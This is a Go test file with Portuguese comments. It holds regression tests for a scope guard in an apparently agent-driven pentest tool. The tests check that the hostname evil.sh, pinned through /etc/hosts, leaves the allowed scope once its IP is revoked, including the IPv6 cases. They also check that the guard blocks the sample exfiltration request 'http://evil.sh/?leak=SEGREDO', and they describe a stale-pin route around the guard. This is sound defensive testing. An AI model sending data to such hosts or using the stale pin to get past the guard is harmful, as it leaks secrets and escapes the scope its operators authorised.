package tool

import (
	"testing"

	"cangaceiro/guard"
	"cangaceiro/scope"
)

func TestFuroA_PortaoBarraExfilAposDel(t *testing.T) {
	sc := scope.Parse([]string{"172.16.1.0/24"})
	tl := newHostsTool(sc, true, nil)
	tl.applyAutoScope("172.16.1.169", []string{"evil.sh"})
	tl.applyAutoScope("172.16.1.170", []string{"evil.sh"})
	tl.revokeAutoScope([]string{"172.16.1.170"})

	g := &guard.Guard{AutoApprove: true, Scope: sc, NetworkTools: map[string]bool{"http_request": true}}
	preview := `{"url":"http://evil.sh/?leak=SEGREDO"}`
	in, out := sc.ClassifyTargets("http_request", preview)
	ok, motivo := g.Check("http_request", preview)
	t.Logf("ClassifyTargets in=%v out=%v | guard.Check ok=%v motivo=%q", in, out, ok, motivo)
	if sc.InScope("evil.sh") {
		t.Fatalf("evil.sh NÃO pode seguir no escopo após o del do IP atual")
	}
	if ok || len(out) == 0 {
		t.Fatalf("esperava o portão BARRAR evil.sh (fora do escopo); ok=%v out=%v", ok, out)
	}
	t.Logf("OK: o portão recusa conectar evil.sh -> exfiltração fechada")
}

func TestFuroA_PinObsoletoReabreExfil(t *testing.T) {
	sc := scope.Parse([]string{"172.16.1.0/24"})
	tl := newHostsTool(sc, true, nil)

	a1 := tl.applyAutoScope("172.16.1.169", []string{"evil.sh"})
	if !sc.InScope("evil.sh") {
		t.Fatalf("pré-condição: evil.sh deveria entrar no escopo no add #1; a1=%v", a1)
	}
	a2 := tl.applyAutoScope("172.16.1.170", []string{"evil.sh"})

	rev := tl.revokeAutoScope([]string{"172.16.1.170"})

	still := sc.InScope("evil.sh")
	t.Logf("add#1=%v add#2(skip)=%v revogados=%v  InScope(evil.sh) apos del .170 = %v", a1, a2, rev, still)
	if still {
		t.Errorf("FURO A REABERTO: evil.sh continua InScope apos del do IP atual (.170); " +
			"sem linha em /etc/hosts passaria a resolver por DNS externo -> exfil")
	}
}

func TestFuroA_Controle_UmAddDelPeloIPRevoga(t *testing.T) {
	sc := scope.Parse([]string{"172.16.1.0/24"})
	tl := newHostsTool(sc, true, nil)
	tl.applyAutoScope("172.16.1.169", []string{"evil.sh"})
	rev := tl.revokeAutoScope([]string{"172.16.1.169"})
	if len(rev) != 1 || sc.InScope("evil.sh") {
		t.Fatalf("controle: um add + del pelo mesmo IP deveria revogar; revogados=%v InScope=%v", rev, sc.InScope("evil.sh"))
	}
}

func TestFuroA_IPv6PinCruVsCanonico(t *testing.T) {
	sc := scope.Parse([]string{"2001:db8::/32"})
	tl := newHostsTool(sc, true, nil)
	raw := "2001:0db8:0000:0000:0000:0000:0000:0001"
	if !sc.InScope(raw) {
		t.Skipf("ambiente não considerou %s InScope; pulando", raw)
	}
	tl.applyAutoScope(raw, []string{"evil.sh"})
	if !sc.InScope("evil.sh") {
		t.Fatalf("pré-condição: evil.sh deveria entrar no escopo")
	}
	rev := tl.revokeAutoScope([]string{"2001:db8::1"})
	still := sc.InScope("evil.sh")
	t.Logf("pin_cru=%q del_canonico=2001:db8::1 revogados=%v InScope=%v", raw, rev, still)
	if still {
		t.Errorf("FURO A (IPv6): del pela forma canônica removeria a linha mas não revoga o pin cru -> evil.sh sobra InScope")
	}
}
